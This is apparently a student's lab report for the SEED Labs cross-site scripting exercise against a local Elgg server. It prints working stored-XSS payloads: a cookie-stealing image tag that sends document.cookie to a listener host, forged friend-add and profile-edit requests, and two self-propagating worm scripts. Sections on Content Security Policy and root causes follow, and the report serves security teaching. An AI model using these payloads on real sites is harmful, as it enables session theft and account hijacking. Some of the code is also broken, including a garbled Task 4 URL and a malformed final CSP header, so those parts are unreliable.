# SEEDLabs - Cross-Site Scripting (XSS) Attack Lab 

This report documents the activities completed for the SEEDLabs Cross-Site Scripting (XSS) Attack Lab.

## Tools and Environment
* SEEDLabs SQL Injection: Docker containers` www-10.9.0.5` and `mysql-10.9.0.6` built from `Labsetup.zip` (SEEDLabs website) [da controllare]
* Docker version 29.8.2
* BURP Suite Proxy v2026.12.4
* Network configuration: port publishing maps container port `80` to `127.0.0.1:80` via `docker-compose.yml`, and `/etc/hosts` maps `127.0.0.1` to `www.seed-server.com`, `www.example32a.com`, `www.example32b.com`, `www.example32c.com`, `www.example60.com`, `www.example70.com`.

Several user accounts are pre-configured on the Elgg server:

``` sql
----------------------------
UserName | Password
----------------------------
admin    | seedelgg
alice    | seedalice
boby     | seedboby
charlie  | seedcharlie
samy     | seedsamy
----------------------------
```

### Task 1: Posting a Malicious Message to Display an Alert Window
> Embed a JavaScript program inside an Elgg profile so that any user viewing the profile executes the script in their browser.

![alt text](screen01.png)

**Inline Script Approach:**

1. Login as `Alice` with the password `seedalice`
2. Go to the `Edit profile` page
![alt text](screen02.png)
3. Write `<script>alert('XSS');</script>` in the field of Brief description
4. Save the changes

>[!NOTE]
>Because Elgg's built-in XSS countermeasures (`HTMLawed` and `htmlspecialchars()`) are intentionally disabled in this lab, the browser interprets the injected `<script>` tag as executable code.

Any user who views Alice's profile, also without login, will see the alert window.

![alt text](screen03.png)

**External Script Approach:**
To run a long JavaScript it is possible to store the JavaScript program in a standalone file.

1. Create `myscript.js`:
```js
document.title = "Profilo modificato da XSS";
const banner = document.createElement("div");
banner.textContent = "Script esterno eseguito su questa pagina!";
banner.style.backgroundColor = "#ffeb3b";
banner.style.color = "#000000";
banner.style.padding = "10px";
banner.style.textAlign = "center";
banner.style.fontWeight = "bold";
document.body.prepend(banner);
```
2. Start a local Python HTTP server on port 8000 from 
```
$ py -m http.server 8000
Serving HTTP on :: port 8000 (http://[::]:8000/) ...
```
3. Login as `Alice` with the password `seedalice`
4. Go to the `Edit profile` page
5. Write `<script type="text/javascript" src="http://127.0.0.1:8000/myscript.js"></script>` in the field of Brief description
6. Save the changes

Any user who views Alice's profile will fetch and execute the external script, displaying a yellow banner at the top of the page.

![alt text](screen04.png)

### Task 2: Posting a Malicious Message to Display Cookies
>Display the victim's session cookies in an alert window using `document.cookie`

1. Login as `Alice` with the password `seedalice`
2. Go to the `Edit profile` page
3. Write `<script>alert(document.cookie);</script>` in the field of Brief description
4. Save the changes

Any user who views Alice's profile will see the alert window containing the viewer's own session cookies.

![alt text](screen05.png)

### Task 3: Stealing Cookies from the Victim’s Machine
>Exfiltrate the cookies to the attacker's machine

1. Login as `Alice` with the password `seedalice`
2. Go to the `Edit profile` page
3. Write `<script>document.write('<img src=http://10.9.0.1:5555?c='+ escape(document.cookie) + ' >');</script>`  in the field of Brief description
4. Save the changes

On the attacker's machine:
1. Started a persistent TCP listener using `ncat` on port `5555`

The listener capture an incoming HTTP GET request containing the victim's cookies.

![alt text](screen06.png)

### Task 4: Becoming the Victim’s Friend

> Write an XSS worm that adds Samy as a friend to any other user that visits Samy’s page.

![alt text](screen07.png)

A legitimate friends-addition request cointain anti-CSRF parameter like `__elgg_ts`, that is a timestamp, and `__elgg_token`, that is a session security token. The server validates them on state-changing actions to verify that the request originated from an authenticated page.

Payload:
```html
<script type="text/javascript">
window.onload = function () {
    var Ajax=null;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts; 
    var token="&__elgg_token="+elgg.security.token.__elgg_token; 
    var sendurl= "http://www.seed-server.com/profile/samy/action/friends/add?friend=59+te+token+ts+token"
    Ajax=new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.send();
}
</script>
```

1. Login as `Samy` with the password `seedsamy`
2. Go to the `Edit profile` page
3. Click on `Edit HTML` at the top right of the `About Me` text field
3. Write the script above in the field 
4. Save the changes

Any user who views Samy's profile automatically sends the forged request and becomes Samy's friend.

![alt text](screen08.png)
![alt text](screen09.png)

>[!NOTE]
> The "About Me" field of edit profile page provides Editor mode and Text mode. The Editor mode adds extra HTML code to the text typed into the field, while the Text mode does not. To carry out the task the Text mode shoul be enabled.
>If the Elgg application only provide the Editor mode the script does not work because the rich-text editor HTML-encodes special characters and wraps text in `<p>` tags, causing the browser to render the script as harmless text instead of executing it.

### Task 5: Modifying the Victim’s Profile

>Modify the victim’s `About me` field when the victim visits Samy’s page. 

To write a script that do this it is needed to analize how legitimate user edits or modifies his/her profile.

``` http
POST /action/profile/edit HTTP/1.1
Host: www.seed-server.com
Content-Length: 2538
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarys7Vi1in07RrrBnEc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Origin: http://www.seed-server.com
Referer: http://www.seed-server.com/profile/alice/edit
Cookie: Elgg=22h55fh9242204i9jrglob930r
Connection: keep-alive

------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="__elgg_token"

gMy7n6hNZNp0kaGGKfPYVw
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="__elgg_ts"

1798554389
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="name"

Alice
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="description"

<p>I love carrots!</p>

------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[description]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="briefdescription"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[briefdescription]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="location"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[location]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="interests"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[interests]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="skills"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[skills]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="contactemail"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[contactemail]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="phone"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[phone]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="mobile"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[mobile]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="website"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[website]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="twitter"


------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="accesslevel[twitter]"

2
------WebKitFormBoundarys7Vi1in07RrrBnEc
Content-Disposition: form-data; name="guid"

56
------WebKitFormBoundarys7Vi1in07RrrBnEc--
```

The `POST` request encoded as `multipart/form-data`, carrying the profile edit form fields separated by the `----WebKitFormBoundarynEAAdEJQlBUM08sw` delimiter.

The important fields of the profile edit form is:
* `__elgg_token`
* `__elgg_ts`
* `name`
* `description`
* `accesslevel[description]`
* `guid`

Payload:
```html
<script type="text/javascript">
window.onload = function(){
    var userName="&name="+elgg.session.user.name;
    var guid="&guid="+elgg.session.user.guid;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    var description="&description= Samy"; 
    var accesslevel = "&accesslevel[description]= 2"

    var samyGuid=59;
    var content= token + ts+ userName + description + accesslevel +guid ;

    var sendurl="http://www.seed-server.com/action/profile/edit";
    if(elgg.session.user.guid!=samyGuid) 
    {
        var Ajax=null;
        Ajax=new XMLHttpRequest();
        Ajax.open("POST", sendurl, true);
        Ajax.setRequestHeader("Content-Type",
        "application/x-www-form-urlencoded");
        Ajax.send(content);
    }
};
</script>
```

1. Login as `Samy` with the password `seedsamy`
2. Go to the `Edit profile` page
3. Click on `Edit HTML` at the top right of the `About Me` text field
4. Write the script above in the field 
5. Save the changes

To any user who views Samy's profile will be modified the `About Me` field with the text `Samy`.

![alt text](screen11.png)

>[!NOTE]
> The condition `if (elgg.session.user.guid != samyGuid)` prevents the script from executing on Samy's own profile.
>If this condition is removed, as soon as Samy saves his profile (and the browser reloads his profile page), the script executes under Samy's session and overwrites Samy's own About Me field with `Samy`.
>![alt text](screen12.png)

### Task 6: Writing a Self-Propagating XSS Worm

>Implement a worm, which not only modifies the victim’s profile and adds the user “Samy” as a friend, but also add a copy of the worm itself to the victim’s profile, so the victim is turned into an attacker.

**Link Aprroach**

1. Create `myscript.js` file:
```js
window.onload = function() {
    var wormCode = encodeURIComponent('<script type="text/javascript" src="http://127.0.0.1:8000/myscript.js"></script>');

    var userName = "&name=" + elgg.session.user.name;
    var guid = "&guid=" + elgg.session.user.guid;
    var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts;
    var token = "&__elgg_token=" + elgg.security.token.__elgg_token;
    var samyGuid = 59;
    var sendurlAdd = "http://www.seed-server.com/action/friends/add?friend=" + samyGuid + ts + token + ts + token;
    var description = "&description=Samy" + wormCode;
    var content = token + ts + userName + description + "&accesslevel[description]=2" + guid;
    var sendurlEdit = "http://www.seed-server.com/action/profile/edit";

    if (elgg.session.user.guid != samyGuid) {
        
        var AjaxAdd = new XMLHttpRequest();
        AjaxAdd.open("GET", sendurlAdd, true);
        AjaxAdd.send();
        
        var AjaxEdit = new XMLHttpRequest();
        AjaxEdit.open("POST", sendurlEdit, true);
        AjaxEdit.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
        AjaxEdit.send(content);
    }
}

```
2. Start a local Python HTTP server on port 8000 from 
```
$ py -m http.server 8000
Serving HTTP on :: port 8000 (http://[::]:8000/) ...
```
3. Login as `Samy` with the password `seedsamy`
4. Go to the `Edit profile` page
5. Click on `Edit HTML` at the top right of the `About Me` text field
6. Write the script `<script type="text/javascript" src="http://127.0.0.1:8000/myscript.js"></script>` in the field 
7. Save the changes

**DOM Approach**

1. Login as `Samy` with the password `seedsamy`
2. Go to the `Edit profile` page
3. Click on `Edit HTML` at the top right of the `About Me` text field
3. Write the script in the field 
```html
<script id="worm" type="text/javascript">
window.onload = function() {
    var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
    var jsCode = document.getElementById("worm").innerHTML;
    var tailTag = "</" + "script>";
    var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);

    var userName = "&name=" + elgg.session.user.name;
    var guid = "&guid=" + elgg.session.user.guid;
    var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts;
    var token = "&__elgg_token=" + elgg.security.token.__elgg_token;
    var samyGuid = 59;
    var sendurlAdd = "http://www.seed-server.com/action/friends/add?friend=" + samyGuid + ts + token + ts + token;
    var description = "&description=Samy" + wormCode;
    var content = token + ts + userName + description + "&accesslevel[description]=2" + guid;
    var sendurlEdit = "http://www.seed-server.com/action/profile/edit";

    if (elgg.session.user.guid != samyGuid) {
        
        var AjaxAdd = new XMLHttpRequest();
        AjaxAdd.open("GET", sendurlAdd, true);
        AjaxAdd.send();
        
        var AjaxEdit = new XMLHttpRequest();
        AjaxEdit.open("POST", sendurlEdit, true);
        AjaxEdit.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
        AjaxEdit.send(content);
    }
}
</script>
```
4. Save the changes

![alt text](screen13.png)

The HTTP history confirms the self-propagation of the XSS worm: after the initial visit to `/profile/samy`, automated `GET /action/friends/add?friend=59...` and `POST /action/profile/edit` requests are repeatedly triggered across subsequent sessions and profile views, proving that infected profiles actively replicate the payload and force victims to add Samy as a friend.

## CSP

Content Security Policy (CSP) is an HTTP response header that allows web servers to declare which sources of executable code and resources the browser is allowed to trust and execute.

The experiment tests three sites sharing the same `index.html` page:

``` html
<html>
<h2 >CSP Experiment</h2>
<p>1. Inline: Nonce (111-111-111): <span id=’area1’>Failed</span></p>
<p>2. Inline: Nonce (222-222-222): <span id=’area2’>Failed</span></p>
<p>3. Inline: No Nonce: <span id=’area3’>Failed</span></p>
<p>4. From self: <span id=’area4’>Failed</span></p>
<p>5. From www.example60.com: <span id=’area5’>Failed</span></p>
<p>6. From www.example70.com: <span id=’area6’>Failed</span></p>
<p>7. From button click:
<button onclick="alert(’JS Code executed!’)">Click me</button></p>
<script type="text/javascript" nonce="111-111-111">
document.getElementById(’area1’).innerHTML = "OK";
</script>
<script type="text/javascript" nonce="222-222-222">
document.getElementById(’area2’).innerHTML = "OK";
</script>
<script type="text/javascript">
document.getElementById(’area3’).innerHTML = "OK";
</script>
<script src="script_area4.js"> </script>
<script src="http://www.example60.com/script_area5.js"> </script>
<script src="http://www.example70.com/script_area6.js"> </script>
</html>
```

CSP is set by the web server as an HTTP header.

```conf
# Purpose: Do not set CSP policies
<VirtualHost *:80>
    DocumentRoot /var/www/csp
    ServerName www.example32a.com
    DirectoryIndex index.html
</VirtualHost>
# Purpose: Setting CSP policies in Apache configuration
<VirtualHost *:80>
    DocumentRoot /var/www/csp
    ServerName www.example32b.com
    DirectoryIndex index.html
    Header set Content-Security-Policy " \ 
        default-src 'self'; \
        script-src 'self' *.example70.com \
    "
</VirtualHost>
# Purpose: Setting CSP policies in web applications
<VirtualHost *:80> 
    DocumentRoot /var/www/csp
    ServerName www.example32c.com
    DirectoryIndex phpindex.php
</VirtualHost>
```

Instead of accessing `index.html`, the entry point of `www.example32c.com` is `phpindex.php`, which is a PHP program. 

```php
<?php
$cspheader = "Content-Security-Policy:".
"default-src ’self’;".
"script-src ’self’ ’nonce-111-111-111’ *.example70.com".
"";
header($cspheader);
?>
<?php include ’index.html’;?>
```

### Observations when visiting the three websites
* `www.example32a.com`: No CSP header is set, so all six scripts execute and Areas 1, 2, 3, 4, 5, and 6 display OK
    ![alt text](screen14.png)

* `www.example32b.com`: Apache sets `default-src 'self'; script-src 'self' *.example70.com`. Only scripts from the same origin (Area 4) and `www.example70.com` (Area 6) display OK. All inline scripts (Areas 1, 2, 3) and `www.example60.com` (Area 5) are blocked and display Failed.
    ![alt text](screen15.png)

* `www.example32c.com`: PHP sets `default-src 'self'; script-src 'self' 'nonce-111-111-111' *.example70.com`. Therefore, the inline script with the matching nonce (Area 1), the same-origin script (Area 4), and `www.example70.com` (Area 6) display OK. The script with the wrong nonce (Area 2), the inline script without a nonce (Area 3), and `www.example60.com` (Area 5) display Failed.
    ![alt text](screen16.png)

### Observations when clicking the button

Clicking the Click me button triggers the popup only on `www.example32a.com`. 
![alt text](screen17.png)

On `www.example32b.com` and `www.example32c.co`m, CSP blocks inline JavaScript event handlers by default unless `unsafe-inline` is explicitly allowed (and no nonce applies to inline event attributes).

### Modify the Apache configutation
>Change the server configuration on `example32b`, so Areas 5 and 6 display OK.

```conf
<VirtualHost *:80>
    DocumentRoot /var/www/csp
    ServerName www.example32b.com
    DirectoryIndex index.html
    Header set Content-Security-Policy " \
             default-src 'self'; \
             script-src 'self' *.example70.com *.example60.com \
           "
</VirtualHost>

```

![alt text](screen18.png)

### Modify the PHP code

>Change the server configuration on `example32c`, so Areas 1, 2, 4, 5, and 6all display OK. 

```php
<?php
  $cspheader = "Content-Security-Policy:".
               "default-src 'self';".
               "script-src 'self' 'no *.example70.com *.example60.com ".
               "script-src 'unsafe-inline'".
               "";
  header($cspheader);
?>


<?php include 'index.html';?>

```
![alt text](screen19.png)

## Root Causes
The root cause of the vulnerabilities exploited in this lab is the failure to separate untrusted data from executable code in the HTML response, compounded by the intentional disabling of Elgg's output defenses:
* **Missing/disabled sanitization and encoding:** In Elgg, input validation via `HTMLawed` and context-aware output encoding via `htmlspecialchars()` were commented out, allowing `<script>` tags and payloads to persist in profiles and render as active code.
* **Same-origin session & CSRF token exposure:** Because the injected JavaScript runs within the `www.seed-server.com` origin, it can access `document.cookie`, issue authenticated Ajax requests, and read anti-CSRF parameters (`__elgg_ts`, `__elgg_token`) to forge state-changing `GET` and `POST` actions.
* **Lack of Content Security Policy (CSP):** Without CSP headers restricting script origins or requiring nonces, the browser cannot distinguish trusted application code from attacker-supplied inline or external scripts. CSP enforces a strict separation by allowing the server to whitelist trusted script sources. Even if an attacker successfully injects an inline `<script>` or an external `<script src="http://attacker.com/evil.js">`, the browser refuses to execute it because it lacks a valid nonce and does not come from an authorized origin.
